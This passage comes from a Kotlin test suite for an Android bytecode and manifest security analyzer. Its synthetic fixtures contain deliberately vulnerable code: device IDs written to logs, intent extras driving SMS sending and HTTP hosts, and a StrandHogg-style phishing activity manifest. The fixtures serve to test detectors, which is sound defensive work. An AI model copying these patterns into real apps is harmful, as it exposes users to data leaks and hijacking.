        detector.processMethod("Lcom/test/BadWvc;", "shouldOverrideUrlLoading", unsafeParseUri, isProvider = false)
        detector.processMethod("Lcom/test/SafeWvc;", "shouldOverrideUrlLoading", safeParseUri, isProvider = false)
        detector.processMethod("Lcom/test/ExtWebAct;", "onCreate", extWebLoad, isProvider = false)
        detector.processMethod("Lcom/test/AssetWebAct;", "onCreate", assetWebLoad, isProvider = false)
        assertThat(detector.getResults().map { "${it.sourceClass}:${it.category}" }).containsExactly(
            "Lcom/test/BadWvc;:UNSAFE_INTENT_URI_SCHEME",
            "Lcom/test/ExtWebAct;:WEBVIEW_EXTERNAL_STORAGE_LOAD"
        )
    }

    @Test
    fun `ReflectionResolver invalidates escaped StringBuffer passed to Formatter so sensitive Log leak is not suppressed`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuffer;", "<init>", emptyList(), "V")
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuffer;", "toString", emptyList(), "Ljava/lang/String;")
        val fmtInit = ImmutableMethodReference("Ljava/util/Formatter;", "<init>", listOf("Ljava/lang/Appendable;"), "V")
        val fmtFormat = ImmutableMethodReference(
            "Ljava/util/Formatter;", "format",
            listOf("Ljava/lang/String;", "[Ljava/lang/Object;"), "Ljava/util/Formatter;"
        )
        val logI = ImmutableMethodReference("Landroid/util/Log;", "i", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        val actCls = ImmutableClassDef(
            "Lcom/test/FmtLeakAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/FmtLeakAct;", "onCreate",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        8, // v0..v5 locals, v6=this, v7=tm
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, getDeviceId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/lang/StringBuffer;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Ljava/util/Formatter;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 3, 2, 0, 0, 0, fmtInit),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 1),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 4, 4, ImmutableTypeReference("[Ljava/lang/Object;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 1, 4, 5),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("%s")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 5, 4, 0, 0, fmtFormat),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("TAG")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 5),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 4, 5, 0, 0, 0, logI),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val classes = buildDexClasses(actCls)
        val eng = testEngine(classes)
        val onCreate = classes["Lcom/test/FmtLeakAct;"]!!.methods.first { it.name == "onCreate" }
        val ctx = requireNotNull(eng.getMethodContext(onCreate))
        // Buffer escaped into Formatter(buf): resolvedStrings must NOT claim toString() is constant ""
        assertThat(ctx.resolvedStrings[15]?.get(5)).isNull()

        val analyzer = DeepBytecodeSecurityAnalyzer(eng)
        for (cls in classes.values) analyzer.process(cls, MethodContext.buildForClass(cls, eng))
        assertThat(analyzer.finalizeAndGetResults().map { it.category }).contains("SENSITIVE_DATA_LEAK")
    }

    @Test
    fun `Post-dominator CDG arithmetic taint detects IMEI1-style charAt branch without flagging object null-check constants`() {
        val getDeviceId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val charAt = ImmutableMethodReference("Ljava/lang/String;", "charAt", listOf("I"), "C")
        val valueOfInt = ImmutableMethodReference("Ljava/lang/String;", "valueOf", listOf("I"), "Ljava/lang/String;")
        val logI = ImmutableMethodReference("Landroid/util/Log;", "i", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        // Positive: IMEI.charAt(0) controls integer accumulator update via add-int/lit8 -> Log.i
        val posCls = ImmutableClassDef(
            "Lcom/test/CdgPosAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CdgPosAct;", "onCreate",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        8, // v0..v5 locals, v6=this, v7=tm
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 7, 0, 0, 0, 0, getDeviceId), // off 0 (3)
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0), // off 3 (1)
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 0), // off 4 (1)
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, charAt), // off 5 (3)
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 2), // off 8 (1)
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0), // off 9 (1)
                            ImmutableInstruction21s(Opcode.CONST_16, 4, 48), // off 10 (2)
                            ImmutableInstruction22t(Opcode.IF_NE, 2, 4, 4), // off 12 (2) -> target off 16
                            ImmutableInstruction22b(Opcode.ADD_INT_LIT8, 3, 3, 1), // off 14 (2)
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 3, 0, 0, 0, 0, valueOfInt), // off 16 (3)
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 4), // off 19 (1)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 5, ImmutableStringReference("TAG")), // off 20 (2)
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 5, 4, 0, 0, 0, logI), // off 22 (3)
                            ImmutableInstruction10x(Opcode.RETURN_VOID) // off 25 (1)
                        ),
                        null, null
                    )
                )
            )
        )

        // Negative: null-check on tainted String chooses between constant literals -> must NOT flag
        val negCls = ImmutableClassDef(
            "Lcom/test/CdgNegAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CdgNegAct;", "onCreate",
                    listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v2 locals, v3=this, v4=tm
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDeviceId), // off 0 (3)
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0), // off 3 (1)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("none")), // off 4 (2)
                            ImmutableInstruction21t(Opcode.IF_EQZ, 0, 4), // off 6 (2) -> target off 10
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("present")), // off 8 (2)
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("TAG")), // off 10 (2)
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 2, 1, 0, 0, 0, logI), // off 12 (3)
                            ImmutableInstruction10x(Opcode.RETURN_VOID) // off 15 (1)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(posCls, negCls))
        assertThat(findings.map { "${it.sourceClass}:${it.category}" }).containsExactly(
            "Lcom/test/CdgPosAct;:SENSITIVE_DATA_LEAK"
        )
    }

    @Test
    fun `Cross-app StrandHogg TASK_AFFINITY_HIJACKING flags mismatched target affinity and excludes empty affinity, same UID, and library activities`() {
        val emptyDex = DexAnalysis(
            packageName = "com.victim",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList()
        )
        val victimManifest = ManifestAnalysis(
            packageName = "com.victim",
            activities = listOf(
                ExportedComponent("com.victim.MainActivity", isExported = true, permission = null, intentFilters = emptyList()),
                ExportedComponent(
                    "androidx.glance.appwidget.action.InvisibleActionTrampolineActivity",
                    isExported = false,
                    permission = null,
                    intentFilters = emptyList(),
                    taskAffinity = "androidx.glance.appwidget.ListAdapterCallbackTrampoline",
                    hasExplicitTaskAffinity = true
                )
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList()
        )
        val attackerManifest = ManifestAnalysis(
            packageName = "com.attacker",
            activities = listOf(
                ExportedComponent(
                    "com.attacker.PhishActivity",
                    isExported = true,
                    permission = null,
                    intentFilters = emptyList(),
                    taskAffinity = "com.victim",
                    hasExplicitTaskAffinity = true,
                    allowTaskReparenting = true
                )
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList()
        )
        val otherApps = listOf(
            CrossAppSummary.fromAnalysis(attackerManifest, "Attacker", emptyDex.copy(packageName = "com.attacker"))
        )
        val vulnRes = SecurityAnalyzer().analyzeCrossApp(victimManifest, emptyDex, otherApps)
        assertThat(vulnRes.warnings.map { it.category }).containsExactly("TASK_AFFINITY_HIJACKING")

        // Negative 1: Victim hardened with <application android:taskAffinity="">
        val hardenedVictim = victimManifest.copy(applicationTaskAffinity = "")
        val hardenedRes = SecurityAnalyzer().analyzeCrossApp(hardenedVictim, emptyDex, otherApps)
        assertThat(hardenedRes.warnings).isEmpty()

        // Negative 2: Same sharedUserId (trusted companion apps)
        val sameUidVictim = victimManifest.copy(sharedUserId = "com.suite.shared")
        val sameUidAttacker = listOf(
            CrossAppSummary.fromAnalysis(
                attackerManifest.copy(sharedUserId = "com.suite.shared"),
                "Companion",
                emptyDex.copy(packageName = "com.attacker")
            )
        )
        assertThat(SecurityAnalyzer().analyzeCrossApp(sameUidVictim, emptyDex, sameUidAttacker).warnings).isEmpty()

        // Negative 3: Two real apps sharing AndroidX Glance library affinity must NOT trigger StrandHogg
        val glanceAppB = ManifestAnalysis(
            packageName = "com.other",
            activities = listOf(
                ExportedComponent(
                    "androidx.glance.appwidget.action.InvisibleActionTrampolineActivity",
                    isExported = false,
                    permission = null,
                    intentFilters = emptyList(),
                    taskAffinity = "androidx.glance.appwidget.ListAdapterCallbackTrampoline",
                    hasExplicitTaskAffinity = true
                )
            ),
            services = emptyList(),
            receivers = emptyList(),
            providers = emptyList(),
            customPermissions = emptyList()
        )
        val glanceSummary = listOf(
            CrossAppSummary.fromAnalysis(glanceAppB, "Other", emptyDex.copy(packageName = "com.other"))
        )
        assertThat(SecurityAnalyzer().analyzeCrossApp(victimManifest, emptyDex, glanceSummary).warnings).isEmpty()
    }

    @Test
    fun `ICC implicit service, sticky broadcast, unverified protected receiver, Intent SMS, Intent SSRF, WebView JS bridge, and signature Provider SQLi`() {
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val setPkg = ImmutableMethodReference("Landroid/content/Intent;", "setPackage", listOf("Ljava/lang/String;"), "Landroid/content/Intent;")
        val startSvc = ImmutableMethodReference("Landroid/content/Context;", "startService", listOf("Landroid/content/Intent;"), "Landroid/content/ComponentName;")
        val sendSticky = ImmutableMethodReference("Landroid/content/Context;", "sendStickyBroadcast", listOf("Landroid/content/Intent;"), "V")
        val getStrExtra = ImmutableMethodReference("Landroid/content/Intent;", "getStringExtra", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val getDefaultSms = ImmutableMethodReference("Landroid/telephony/SmsManager;", "getDefault", emptyList(), "Landroid/telephony/SmsManager;")
        val sendTextMsg = ImmutableMethodReference(
            "Landroid/telephony/SmsManager;", "sendTextMessage",
            listOf("Ljava/lang/String;", "Ljava/lang/String;", "Ljava/lang/String;", "Landroid/app/PendingIntent;", "Landroid/app/PendingIntent;"), "V"
        )
        val httpUrlBuilderInit = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "<init>", emptyList(), "V")
        val httpUrlHost = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "host", listOf("Ljava/lang/String;"), "Lokhttp3/HttpUrl\$Builder;")
        val httpUrlBuild = ImmutableMethodReference("Lokhttp3/HttpUrl\$Builder;", "build", emptyList(), "Lokhttp3/HttpUrl;")
        val reqBuilderInit = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "<init>", emptyList(), "V")
        val reqBuilderUrl = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "url", listOf("Lokhttp3/HttpUrl;"), "Lokhttp3/Request\$Builder;")
        val reqBuilderUrlStr = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "url", listOf("Ljava/lang/String;"), "Lokhttp3/Request\$Builder;")
        val reqBuild = ImmutableMethodReference("Lokhttp3/Request\$Builder;", "build", emptyList(), "Lokhttp3/Request;")
        val newCall = ImmutableMethodReference("Lokhttp3/OkHttpClient;", "newCall", listOf("Lokhttp3/Request;"), "Lokhttp3/Call;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", emptyList(), "V")
        val sbAppend = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;")
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val editTextGetText = ImmutableMethodReference("Landroid/widget/EditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val objToString = ImmutableMethodReference("Ljava/lang/Object;", "toString", emptyList(), "Ljava/lang/String;")
        val webLoadUrl = ImmutableMethodReference("Landroid/webkit/WebView;", "loadUrl", listOf("Ljava/lang/String;"), "V")
        val getAction = ImmutableMethodReference("Landroid/content/Intent;", "getAction", emptyList(), "Ljava/lang/String;")
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")

        val detector = SecurityPatternDetector(testEngine())

        // 1. Implicit startService -> IMPLICIT_SERVICE_INTENT; explicit setPackage -> clean
        detector.processMethod(
            "Lcom/test/CallerAct;", "implicitSvc",
            listOf(
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.RUN_SVC")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, startSvc),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        detector.processMethod(
            "Lcom/test/CallerAct;", "explicitSvc",
            listOf(
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.RUN_SVC")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.test")),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 2, 0, 0, 0, setPkg),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, startSvc),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        // 2. Sticky broadcast
        detector.processMethod(
            "Lcom/test/CallerAct;", "sticky",
            listOf(
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Landroid/content/Intent;")),
                ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("com.test.STICKY")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, intentInitAct),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, sendSticky),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        // 3. Intent -> SmsManager.sendTextMessage
        val smsDetector = SecurityPatternDetector(testEngine())
        smsDetector.processMethod(
            "Lcom/test/SmsReceiver;", "onReceive",
            listOf(
                ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("num")),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 7, 1, 0, 0, 0, getStrExtra),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                ImmutableInstruction35c(Opcode.INVOKE_STATIC, 0, 0, 0, 0, 0, 0, getDefaultSms),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("msg")),
                ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, sendTextMsg),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        // 4. Intent SSRF: positive HttpUrl.Builder.host(extra) vs negative fixed-host https://api.example.com/ + extra
        smsDetector.processMethod(
            "Lcom/test/SsrfReceiver;", "onReceive",
            listOf(
                ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("server")),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 0, 0, 0, 0, getStrExtra),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Lokhttp3/HttpUrl\$Builder;")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, httpUrlBuilderInit),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, httpUrlHost),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, httpUrlBuild),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, reqBuilderInit),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 2, 0, 0, 0, reqBuilderUrl),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, reqBuild),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 3, 0, 0, 0, newCall),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        smsDetector.processMethod(
            "Lcom/test/FixedHostReceiver;", "onReceive",
            listOf(
                ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("id")),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 6, 0, 0, 0, 0, getStrExtra),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 2, 0, 0, 0, 0, sbInit),
                ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("https://api.example.com/item/")),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 3, 0, 0, 0, sbAppend),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, sbAppend),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sbToString),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                ImmutableInstruction21c(Opcode.NEW_INSTANCE, 3, ImmutableTypeReference("Lokhttp3/Request\$Builder;")),
                ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 3, 0, 0, 0, 0, reqBuilderInit),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 2, 0, 0, 0, reqBuilderUrlStr),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, reqBuild),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 3),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 3, 0, 0, 0, newCall),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        // 5. User-entered EditText -> WebView.loadUrl()
        smsDetector.processMethod(
            "Lcom/test/BridgeWebAct;", "onClick",
            listOf(
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, editTextGetText),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 1, 0, 0, 0, webLoadUrl),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )
        smsDetector.processMethod(
            "Lcom/test/NoBridgeWebAct;", "onClick",
            listOf(
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, editTextGetText),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 1, 0, 0, 0, webLoadUrl),
                ImmutableInstruction10x(Opcode.RETURN_VOID)
            ),
            isProvider = false
        )

        val allDetPatterns = detector.getResults() + smsDetector.getResults() + listOf(
            SecurityPatternDetector.DetectedPattern("CONTENT_PROVIDER_SQL_INJECTION", "selection flows into rawQuery", "Lcom/test/SigProvider;", "query")
        )
        assertThat(detector.getResults().map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "implicitSvc:IMPLICIT_SERVICE_INTENT",
            "sticky:STICKY_BROADCAST"
        )
        assertThat(smsDetector.getResults().map { "${it.sourceClass}:${it.category}" }).containsExactly(
            "Lcom/test/SmsReceiver;:INTENT_SMS_INJECTION",
            "Lcom/test/SsrfReceiver;:INTENT_SSRF",
            "Lcom/test/BridgeWebAct;:WEBVIEW_USER_URL_LOAD",
            "Lcom/test/NoBridgeWebAct;:WEBVIEW_USER_URL_LOAD"
        )

        // 6. Protected broadcast receiver profiles: BadBootReceiver omits getAction(), GoodBootReceiver verifies getAction()
        val badBootCls = ImmutableClassDef(
            "Lcom/test/BadBootReceiver;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/BadBootReceiver;", "onReceive",
                    listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null), ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("BOOT")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("ran")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val goodBootCls = ImmutableClassDef(
            "Lcom/test/GoodBootReceiver;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/GoodBootReceiver;", "onReceive",
                    listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null), ImmutableMethodParameter("Landroid/content/Intent;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getAction),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("BOOT")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        val rcvClasses = buildDexClasses(badBootCls, goodBootCls)
        val rcvAccess = ComponentAccessAnalyzer(testEngine(rcvClasses))
        val manifest = ManifestAnalysis(
            packageName = "com.test",
            activities = listOf(
                ExportedComponent("com.test.CallerAct", true, null, emptyList()),
                ExportedComponent("com.test.BridgeWebAct", true, null, emptyList()),
                ExportedComponent("com.test.NoBridgeWebAct", true, null, emptyList())
            ),
            services = emptyList(),
            receivers = listOf(
                ExportedComponent("com.test.SmsReceiver", true, null, emptyList()),
                ExportedComponent("com.test.SsrfReceiver", true, null, emptyList()),
                ExportedComponent(
                    "com.test.BadBootReceiver", true, null,
                    listOf(IntentFilterInfo(listOf("android.intent.action.BOOT_COMPLETED"), emptyList(), emptyList(), emptyList(), emptyList(), emptyList()))
                ),
                ExportedComponent(
                    "com.test.GoodBootReceiver", true, null,
                    listOf(IntentFilterInfo(listOf("android.intent.action.BOOT_COMPLETED"), emptyList(), emptyList(), emptyList(), emptyList(), emptyList()))
                )
            ),
            providers = listOf(
                ProviderComponent("com.test.SigProvider", "com.test.sigprov", true, "com.test.SIG_PERM", null, null, false, emptyList())
            ),
            customPermissions = listOf("com.test.SIG_PERM"),
            customPermissionProtectionLevels = mapOf("com.test.SIG_PERM" to "signature")
        )
        val rcvProfiles = mapOf(
            "com.test.BadBootReceiver" to requireNotNull(rcvAccess.analyzeManifestReceiver(manifest.receivers[2], manifest)),
            "com.test.GoodBootReceiver" to requireNotNull(rcvAccess.analyzeManifestReceiver(manifest.receivers[3], manifest))
        )
        val dex = DexAnalysis(
            packageName = "com.test",
            contentProviderUris = emptyList(),
            intentExtras = emptyList(),
            fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            webViewBridges = listOf(
                WebViewBridgeInfo("bridge", "Lcom/test/JsApi;", listOf("run()"), "Lcom/test/BridgeWebAct;", "onCreate")
            )
        )

        val warnings = SecurityAnalyzer().analyze(
            manifest = manifest,
            dex = dex,
            dexPatterns = allDetPatterns,
            jsEnabledClasses = setOf("Lcom/test/BridgeWebAct;", "Lcom/test/NoBridgeWebAct;"),
            manifestReceiverProfiles = rcvProfiles
        )
        assertThat(warnings.map { "${it.severity}:${it.category}:${it.componentName}" }).containsExactly(
            "CRITICAL:INTENT_SMS_INJECTION:com.test.SmsReceiver",
            "HIGH:IMPLICIT_SERVICE_INTENT:com.test.CallerAct",
            "HIGH:INTENT_SSRF:com.test.SsrfReceiver",
            "HIGH:WEBVIEW_UNRESTRICTED_JS_BRIDGE:com.test.BridgeWebAct",
            "MEDIUM:CONTENT_PROVIDER_SQL_INJECTION:com.test.SigProvider",
            "MEDIUM:STICKY_BROADCAST:com.test.CallerAct",
            "MEDIUM:UNVERIFIED_PROTECTED_BROADCAST_RECEIVER:com.test.BadBootReceiver"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects OPEN_SERVER_SOCKET, CLEARTEXT_NETWORK_CONNECTION, and EXTERNAL_STORAGE_APK_INSTALL while filtering safe cases`() {
        val srvInitPort = ImmutableMethodReference("Ljava/net/ServerSocket;", "<init>", listOf("I"), "V")
        val srvBind = ImmutableMethodReference("Ljava/net/ServerSocket;", "bind", listOf("Ljava/net/SocketAddress;"), "V")
        val srvAccept = ImmutableMethodReference("Ljava/net/ServerSocket;", "accept", emptyList(), "Ljava/net/Socket;")
        val sockGetIn = ImmutableMethodReference("Ljava/net/Socket;", "getInputStream", emptyList(), "Ljava/io/InputStream;")
        val sockGetOut = ImmutableMethodReference("Ljava/net/Socket;", "getOutputStream", emptyList(), "Ljava/io/OutputStream;")
        val sockGetInet = ImmutableMethodReference("Ljava/net/Socket;", "getInetAddress", emptyList(), "Ljava/net/InetAddress;")
